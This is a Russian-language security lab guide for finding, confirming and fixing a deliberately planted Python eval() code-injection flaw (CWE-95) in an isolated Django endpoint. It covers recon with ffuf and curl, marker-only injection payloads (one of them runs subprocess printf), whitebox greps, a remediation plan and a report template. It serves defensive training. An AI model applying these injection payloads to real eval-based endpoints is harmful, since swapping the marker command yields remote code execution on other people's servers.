# LAB-05 — Выполнение Python-кода через eval() (CWE-95)

В Blackbox сначала составить карту доступных функций и выявить кандидат на динамическую обработку ввода. Адрес изолированного лабораторного обработчика раскрывается только после этапа discovery/Whitebox.
**Порядок:** Blackbox → Whitebox → remediation → retest

## 1. Цель и границы

Проверить, приводит ли пользовательский параметр к динамическому исполнению Python-кода в процессе Django. Это лабораторный маршрут ветки broken. Проверки ограничены безвредным маркером, без чтения секретов, сетевого доступа, persistence и выхода из контейнера.

## 2. Подготовка

**Общая настройка vulnerable overlay и reader session:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md), разделы 1–4.

Использовать loopback-only Compose overlay и отдельную тестовую учётную запись. Проверить, что публичный tunnel не запущен. Зафиксировать commit SHA, контейнер и время теста.

## 3. Blackbox — разведка обработчиков из Kali до безопасного PoC

### 3.0 Самостоятельное обнаружение HTTP-маршрута до проверки уязвимости

На этом этапе endpoint ещё неизвестен. Не копируйте путь из разделов эксплуатации и не отправляйте запросы на предполагаемый маршрут. Сначала соберите фактическую поверхность приложения: HTML-ссылки, form actions, подключённые ресурсы и результаты ограниченного content discovery. Весь поиск ниже ограничен локальным vulnerable overlay на TCP 8001.

```bash
curl -sS -D lab-recon-root.headers -o lab-recon-root.html http://127.0.0.1:8001/
head -n 1 lab-recon-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab-recon-root.html | sort -u
curl -sS -D lab-recon-robots.headers -o lab-recon-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab-recon-sitemap.headers -o lab-recon-sitemap.xml http://127.0.0.1:8001/sitemap.xml
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab-route-prefixes.txt
printf '%s\n' 'admin' 'redirect' 'csrf' 'idor' 'rce' 'cve' 'sqli' 'upload' > lab-route-groups.txt
printf '%s\n' 'change-state' 'playlists' 'evaluate' 'nltk-model' 'requests-redirect' 'mime' 'django-truncatechars-html' > lab-route-actions.txt
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-two-level.json
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -w lab-route-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-three-level.json
jq -r '.results[] | [.status, .url, .length] | @tsv' lab-recon-two-level.json lab-recon-three-level.json | sort -u
```

Сопоставьте найденные пути с назначением этой LAB по названию ресурса, форме, параметрам и HTTP-методу. Для каждой кандидатной страницы/формы выполните обычный пользовательский workflow в браузере Kali и подтвердите запрос в DevTools → Network; CLI-альтернатива — повторить только уже обнаруженный безопасный GET через `curl -i`. Если маршрут не появился в HTML, robots/sitemap, опубликованной API-схеме или результатах ffuf, это означает, что Blackbox discovery пока не установил его адрес: не подменяйте этот результат заранее известным URL. Зафиксируйте источник каждого обнаружения и только после подтверждения переходите к профильной проверке. Для закрытых/непубликуемых лабораторных маршрутов отдельно отметьте ограничение Blackbox и подтвердите фактическую регистрацию маршрута на Whitebox-этапе через Django URL resolver.

### 3.1 Обнаружение поверхности

Через обычный браузер Kali и DevTools → Network пройдите доступные функции, формы, инструменты импорта/поиска и AJAX-операции. Выделите POST endpoints и запишите поля, Content-Type, требуемую роль, ограничения длины и формат ответа. Burp Proxy — необязательная альтернатива. При наличии OWASP ZAP выполните Spider в Context http://127.0.0.1:8001; это необязательная альтернатива ручному обходу. Без ZAP используйте следующий CLI-маршрут discovery (Kali, только loopback):

```bash
curl -sS -i "http://127.0.0.1:8001/"
curl -sS "http://127.0.0.1:8001/" | grep -Eo '(href|action)="[^"]+"' | sort -u
curl -sS -i "http://127.0.0.1:8001/api/docs/"
curl -sS "http://127.0.0.1:8001/api/v1/openapi.json" | jq -r '.paths | keys[]'
test -r /usr/share/seclists/Discovery/Web-Content/common.txt
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "http://127.0.0.1:8001/FUZZ" -mc all -fc 404 -rate 5 -t 5
```

Команды показывают только опубликованные ссылки/формы, документированные API paths и кандидатов из небольшого словаря. Каждый POST-кандидат подтвердите штатным workflow и отдельным curl -i; не отправляйте PoC на произвольные найденные маршруты. После обнаружения зафиксируйте фактические method, path, поля, Content-Type и роль.

### 3.2 Анализ обнаруженного кандидата

1. Не просматривать Python views до фиксации Blackbox evidence. На этом шаге команды чтения исходного кода намеренно не выполняются: сначала фиксируются только внешние HTTP-наблюдения.

2. Найти маршрут, который принимает выражение/шаблон/формулу от пользователя, либо обнаружить изолированный lab route через content discovery. Сначала сохраните главную страницу и видимые ссылки:

   ```bash
   curl -sS -D lab05-home.headers -o lab05-home.html http://127.0.0.1:8001/
   grep -Eo '(href|action)="[^"]+"' lab05-home.html | sort -u
   ```

   После пассивного обхода допускается ограниченный поиск только на loopback:

   ```bash
   ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u 'http://127.0.0.1:8001/FUZZ' -mc all -fc 404 -rate 5 -t 5
   ```

   Каждый найденный маршрут подтвердите вручную и запишите источник обнаружения. Не считайте путь уязвимым только по факту его существования.

3. Отправить штатный baseline с простым арифметическим выражением, если фактический контракт формы допускает такой ввод:

   ```bash
   curl -sS -D lab05-baseline.headers -o lab05-baseline.json -b reader.cookies -X POST --data-urlencode 'expression=1+1' http://127.0.0.1:8001/_lab/rce/evaluate/
   head -n 1 lab05-baseline.headers
   cat lab05-baseline.json
   ```

   Для текущего fixture ожидается результат 2. Если фактический маршрут/поле отличаются, используйте только обнаруженные в DevTools значения.

4. Отправить некорректное значение и зафиксировать, как приложение обрабатывает ошибку:

   ```bash
   curl -sS -D lab05-invalid.headers -o lab05-invalid.json -b reader.cookies -X POST --data-urlencode 'expression=__import__(invalid)' http://127.0.0.1:8001/_lab/rce/evaluate/
   head -n 1 lab05-invalid.headers
   cat lab05-invalid.json
   ```

   Ожидается контролируемая ошибка HTTP 400; не используйте команды чтения файлов, сетевые вызовы или shell execution.

5. Установить, отражается ли результат вычисления в HTTP response и влияет ли ввод на серверную обработку. Сохраните только безопасный marker response:

   ```bash
   curl -sS -D lab05-marker.headers -o lab05-marker.json -b reader.cookies -X POST --data-urlencode "expression=__import__('builtins').str('LAB-RCE-CLI-MARKER')" http://127.0.0.1:8001/_lab/rce/evaluate/
   grep -F 'LAB-RCE-CLI-MARKER' lab05-marker.json
   sha256sum lab05-marker.headers lab05-marker.json
   ```

   Marker должен быть результатом вычисления, а не простым отражением входной строки. Сопоставьте его с baseline и negative control.

### 3.3 Безопасное подтверждение

Только на изолированном vulnerable стенде использовать фиксированный marker PoC, который выводит LAB-RCE-OK и не читает файлы, переменные окружения, секреты, не открывает сеть и не меняет систему вне временного процесса. Сохранить запрос/ответ, timestamp и SHA-256 артефакта. Не расширять payload до интерактивной оболочки или произвольного доступа.

### Командный сценарий: разведка форм и API

```bash
curl -sS -i http://127.0.0.1:8001/
curl -sS -i http://127.0.0.1:8001/api/docs/
curl -sS -i http://127.0.0.1:8001/api/v1/openapi.json
curl -sS http://127.0.0.1:8001/ | grep -Ein '<form|textarea|input|expression|evaluate'
```

**Пояснение каждой команды:**

- `curl -sS -i http://127.0.0.1:8001/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS -i http://127.0.0.1:8001/api/docs/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/api/docs/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS -i http://127.0.0.1:8001/api/v1/openapi.json` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/api/v1/openapi.json`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers.
- `curl -sS http://127.0.0.1:8001/ | grep -Ein '<form|textarea|input|expression|evaluate'` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter и показывает ошибки.


Fixture endpoint `/_lab/rce/evaluate/` изолирован в vulnerable URLconf и не обязан иметь ссылку в интерфейсе. В отчёте отделяйте обнаружение реального workflow от проверки заранее известного учебного endpoint.


### 3.4 Blackbox-гипотеза

Возврат маркера, созданного локальной командой, указывает на выполнение команды на серверной стороне в контексте приложения. Одного отражения строки, принятия параметра или HTTP 200 недостаточно: маркер должен быть результатом операции, а не просто эхо входа.
### 3.5 Эксплуатация уязвимости в Blackbox

Используйте только безвредное выражение, запускающее фиксированный `printf` с маркером. Команда не читает файлы, переменные окружения, секреты и не создаёт сетевых соединений.

```bash
curl -sS -D lab05-exploit.headers -o lab05-exploit.json -b reader.cookies -X POST --data-urlencode "expression=__import__('subprocess').run(['printf','LAB-RCE-EXPLOIT-MARKER'],capture_output=True,text=True).stdout" http://127.0.0.1:8001/_lab/rce/evaluate/
head -n 1 lab05-exploit.headers
grep -F 'LAB-RCE-EXPLOIT-MARKER' lab05-exploit.json
```

Возвращённый маркер подтверждает выполнение системной команды через контролируемое выражение. Не заменяйте payload на reverse shell, чтение файлов или команды закрепления.


## 4. Whitebox — первопричина

Перед просмотром исходников выполните поиск обработчика и всех динамических интерпретаторов в PowerShell на хосте из корня checkout:

```powershell
rg -n "insecure_expression_evaluator|eval[(]|exec[(]|compile[(]|expression" transfer config
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import os; print('WEB_UID=', os.getuid(), 'WEB_GID=', os.getgid())"
```

**Пояснение каждой команды:**

- `rg -n "insecure_expression_evaluator|eval[(]|exec[(]|compile[(]|expression" transfer config` — `rg` ищет вызов/функцию в исходниках и показывает файл/строку.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import os; print('WEB_UID=', os.getuid(), 'WEB_GID=', os.getgid())"` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере.


rg -n показывает путь и номер строки каждого совпадения; шаблон ищет уязвимый view, вызовы eval/exec/compile и имя входного поля. Команда внутри web-контейнера выводит только UID/GID процесса, не переменные окружения и не секреты.

1. Проследить маршрут до insecure_expression_evaluator. Команда показывает URL mapping и view:

   ```bash
   rg -n -C 4 'insecure_expression_evaluator|_lab/rce/evaluate' config/vulnerable_urls.py transfer
   ```

2. Проверить, передаётся ли пользовательская строка непосредственно в eval(). Откройте контекст найденной функции:

   ```bash
   rg -n -A 55 'def insecure_expression_evaluator' transfer/vulnerable_views.py
   ```

   Зафиксируйте источник значения, вызов eval и место, где результат попадает в ответ. Не запускайте произвольные выражения вне ограниченного PoC из этой LAB.

3. Установить доступность builtins и ограничение длины. Команда показывает вызов evaluator и возможные ограничения ввода:

   ```bash
   rg -n -C 5 'eval\(|__builtins__|max_length|len\(.*expression|expression.*\\[:' transfer/vulnerable_views.py transfer
   ```

4. Определить пользователя процесса и контейнерные ограничения, не раскрывая секреты:

   ```bash
   docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import os; print('WEB_UID=', os.getuid()); print('WEB_GID=', os.getgid())"
   docker inspect "$(docker compose -f compose.yaml -f compose.vulnerable.yaml ps -q web)" --format 'ReadonlyRootfs={{.HostConfig.ReadonlyRootfs}} CapDrop={{json .HostConfig.CapDrop}}'
   ```

   Первая команда печатает UID/GID процесса web; вторая — только флаги изоляции контейнера. Не выводите environment variables или mounts с секретами.

5. Проверить, есть ли другие динамические интерпретаторы eval, exec, compile в проекте, и классифицировать каждое вхождение по достижимости:

   ```bash
   rg -n '(^|[^[:alnum:]_])(eval|exec|compile)[[:space:]]*\(' transfer config scripts --glob '*.py'
   ```

   Для каждого совпадения проследите источник аргумента и доступность по маршруту. Само наличие функции в тестах или доверенном коде не означает RCE.

## 5. Воспроизведение тестом

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabRceTests
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabRceTests` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере; `manage.py test` запускает названный regression test.


Фактический вывод теста является доказательством только после успешного запуска. Зафиксируйте тестовую команду и commit SHA.

### Командный сценарий: безопасный PoC выполнения выражения

```bash
curl -sS -i -b reader.cookies -X POST --data-urlencode 'expression=1+1' http://127.0.0.1:8001/_lab/rce/evaluate/
curl -sS -D lab05-rce.headers -o lab05-rce.json -b reader.cookies -X POST --data-urlencode "expression=__import__('builtins').str('LAB-RCE-CLI-MARKER')" http://127.0.0.1:8001/_lab/rce/evaluate/
curl -sS -i -b reader.cookies -X POST --data-urlencode 'expression=__import__(invalid)' http://127.0.0.1:8001/_lab/rce/evaluate/
```

**Пояснение каждой команды:**

- `curl -sS -i -b reader.cookies -X POST --data-urlencode 'expression=1+1' http://127.0.0.1:8001/_lab/rce/evaluate/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/rce/evaluate/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `-X POST` задаёт POST; `--data-urlencode` кодирует поля формы/query.
- `curl -sS -D lab05-rce.headers -o lab05-rce.json -b reader.cookies -X POST --data-urlencode "expression=__import__('builtins').str('LAB-RCE-CLI-MARKER')" http://127.0.0.1:8001/_lab/rce/evaluate/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/rce/evaluate/`. `-sS` скрывает progress meter и показывает ошибки; `-D` сохраняет headers; `-o` сохраняет body; `-b` отправляет cookies из jar; `-X POST` задаёт POST; `--data-urlencode` кодирует поля формы/query.
- `curl -sS -i -b reader.cookies -X POST --data-urlencode 'expression=__import__(invalid)' http://127.0.0.1:8001/_lab/rce/evaluate/` — Отправляет HTTP-запрос на `http://127.0.0.1:8001/_lab/rce/evaluate/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `-X POST` задаёт POST; `--data-urlencode` кодирует поля формы/query.


Первый запрос — арифметический baseline и должен вернуть result `2`. Второй должен вернуть `LAB-RCE-CLI-MARKER`, подтверждая выполнение произвольного Python expression. Третий — negative control, ожидается HTTP 400. PoC не читает файлы, секреты и environment, не открывает сеть и не создаёт persistence.


## 6. Оценка риска

- **CWE-95:** Improper Neutralization of Directives in Dynamically Evaluated Code.
- Подтверждённое: маркерная команда выполнена в контексте web-процесса.
- Потенциальное влияние зависит от прав процесса, файловых mounts, сетевых политик и контейнерных capabilities.
- Не утверждайте escape из контейнера или компрометацию хоста без отдельного подтверждения.

## 7. Рекомендации по устранению уязвимости и ретест

Удалить eval для недоверенного ввода. Если требуется вычисление выражений — определить ограниченную грамматику и безопасный AST evaluator с allowlist узлов/операторов. Не пытаться фильтровать опасные слова регулярными выражениями. После исправления повторить тот же маркерный запрос: он должен быть отклонён без создания процесса; легитимные выражения должны работать.

### Командный сценарий: Whitebox и retest после устранения eval

```powershell
rg -n "eval\(|insecure_expression_evaluator" transfer config
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabRceTests
curl.exe -sS -i -b reader.cookies -X POST --data-urlencode "expression=__import__('builtins').str('LAB-RCE-RETEST')" http://127.0.0.1:8000/_lab/rce/evaluate/
```

**Пояснение каждой команды:**

- `rg -n "eval\(|insecure_expression_evaluator" transfer config` — `rg` ищет вызов/функцию в исходниках и показывает файл/строку.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabRceTests` — Команда управляет Compose-профилем. `-f` выбирает базовый Compose и vulnerable overlay; `exec` запускает команду в работающем контейнере; `manage.py test` запускает названный regression test.
- `curl.exe -sS -i -b reader.cookies -X POST --data-urlencode "expression=__import__('builtins').str('LAB-RCE-RETEST')" http://127.0.0.1:8000/_lab/rce/evaluate/` — Отправляет HTTP-запрос на `http://127.0.0.1:8000/_lab/rce/evaluate/`. `-sS` скрывает progress meter и показывает ошибки; `-i` включает status и headers; `-b` отправляет cookies из jar; `-X POST` задаёт POST; `--data-urlencode` кодирует поля формы/query.


Тест на broken подтверждает намеренно уязвимое поведение, а HTTP 404 на порту 8000 — только изоляцию учебного endpoint. После исправления реального пользовательского workflow повторите его безопасный baseline и убедитесь, что ввод трактуется как данные, а не Python expression.


## 8. Материалы для отчётной документации

Сохранить исходный и исправленный HTTP-запрос, ответы, timestamp, вывод теста, пользователя процесса (без секретов), ограничения контейнера, diff исправления.

> Blackbox-проверка параметра [имя] выявила [фактический результат]. Маркер [значение] был получен [способ], что подтвердило серверное выполнение. Whitebox-анализ установил использование [конкретный sink]. После замены на [защищённый механизм] повторный payload [результат], штатные операции [результат].

## полный паспорт тест-кейса

### Сбор данных и заполнение паспорта по фактическому прогону

На Docker-хосте из корня checkout выполните:

```powershell
git branch --show-current
git rev-parse HEAD
Get-Date -Format o
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

`git branch --show-current` фиксирует ветку (ожидается `broken`); `git rev-parse HEAD` даёт commit SHA для поля «Объект / версия»; `Get-Date -Format o` фиксирует дату/часовой пояс; `docker compose ... ps` подтверждает состояние сервисов. В Kali из каталога с доказательствами выполните:

```bash
sha256sum lab05-rce.headers lab05-rce.json
```

`sha256sum` вычисляет хэш каждого сохранённого HTTP-артефакта. В паспорт перенесите точные URL/методы из команд, ожидаемый результат — из критерия этого LAB, фактический — только из полученных ответов, а статус «подтверждено» ставьте лишь после положительного и отрицательного контроля. В «Доказательства» укажите имена файлов, SHA-256 и timestamp; cookie jars, пароли и секреты не прикладывайте. CVSS не выводите автоматически из CWE/CVE: до оценки фактического воздействия используйте NOT_SCORED.



| Поле | Заполняемые сведения |
|---|---|
| ID / название | LAB-05 — Выполнение Python-выражения через eval() |
| Объект / версия | Playlist Bridge, broken, commit [SHA], локальный изолированный контейнер |
| Методика | Blackbox → Whitebox → remediation → retest |
| Точка входа / метод | POST /_lab/rce/evaluate/; параметр expression |
| CWE / CVE | CWE-95 / CVE отсутствует |
| OWASP WSTG | WSTG v4.2: WSTG-INPV-11 — Code Injection. |
| MITRE ATT&CK | Не назначается автоматически: локальный PoC и CWE/CVE сами по себе не доказывают конкретную технику ATT&CK; указывать технику только при совпадении с фактически наблюдавшимся поведением. |
| CVSS | NOT_SCORED — оценка для приложения не назначена до подтверждения фактического сетевого предусловия, роли, достижимости endpoint и границ контейнера в ручном прогоне. CWE-95 не задаёт CVSS автоматически. |
| Актив / CIA | Процесс web-контейнера, его пользователь и доступные ему ресурсы |
| Предусловия / роль | [аутентификация, роль, доступность endpoint] |
| Инструменты и версии | [Burp/curl/Python/Docker, версии] |
| Разведка | [доступные формы/API, методы, параметры, baseline] |
| Гипотеза | [контролируемый ввод интерпретируется как Python-код] |
| Шаги | [точный POST с безопасным маркером LAB-RCE-OK; только локальный контейнер] |
| Контрольный сценарий | [обычный ввод без исполнения команд] |
| Ожидаемый результат | [возврат маркера, созданного безопасной командой в контейнере] |
| Фактический результат | [ответ, маркер, контекст процесса; без чтения секретов] |
| Доказательства | [request/response, вывод контейнера, timestamp, SHA-256] |
| Статус | [подтверждено / не подтверждено] |
| Whitebox-причина | [view и точка eval, путь пользовательского ввода до sink] |
| Влияние CIA | [доказанное выполнение в контексте процесса; доступные ресурсы] |
| Границы | [не проверялись persistence, внешняя сеть, container escape, доступ к секретам] |
| Риск | [вероятность, влияние, методика и обоснование] |
| Исправление | Удалить eval для недоверенного ввода; использовать безопасный parser/allowlist операций |
| Retest | [тот же маркер отклонён; процесс не создаётся; штатная функция работает] |
| Регрессия | [проверка допустимого пользовательского сценария] |
| Итог | [фактический вывод] |

**Шаблон описания результата:** «В LAB-05 пользовательский параметр [имя] был исследован на возможность интерпретации как кода. Безопасный маркер [значение] дал [фактический результат] в контексте [процесс/контейнер]. Whitebox выявил использование eval() в [файл/функция]. Результат классифицирован как CWE-95. После удаления небезопасного sink тестовый ввод [результат], штатная операция [результат]».

**Приложения:** E-01 baseline; E-02 безопасный PoC и ответ; E-03 Whitebox call chain; E-04 сведения о контексте процесса и ограничениях контейнера; E-05 diff и retest. Указать дату, SHA-256 и назначение каждого артефакта.

## Очистка локальных evidence-файлов

Удалите только локальные HTTP-ответы и wordlists, созданные этой LAB. Общий `reader.cookies` не удаляйте:

```bash
rm -f lab-recon-root.headers lab-recon-root.html lab-recon-robots.headers lab-recon-robots.txt lab-recon-sitemap.headers lab-recon-sitemap.xml lab-recon-two-level.json lab-recon-three-level.json lab-route-prefixes.txt lab-route-groups.txt lab-route-actions.txt lab05-home.headers lab05-home.html lab05-baseline.headers lab05-baseline.json lab05-invalid.headers lab05-invalid.json lab05-marker.headers lab05-marker.json lab05-exploit.headers lab05-exploit.json lab05-rce.headers lab05-rce.json
```
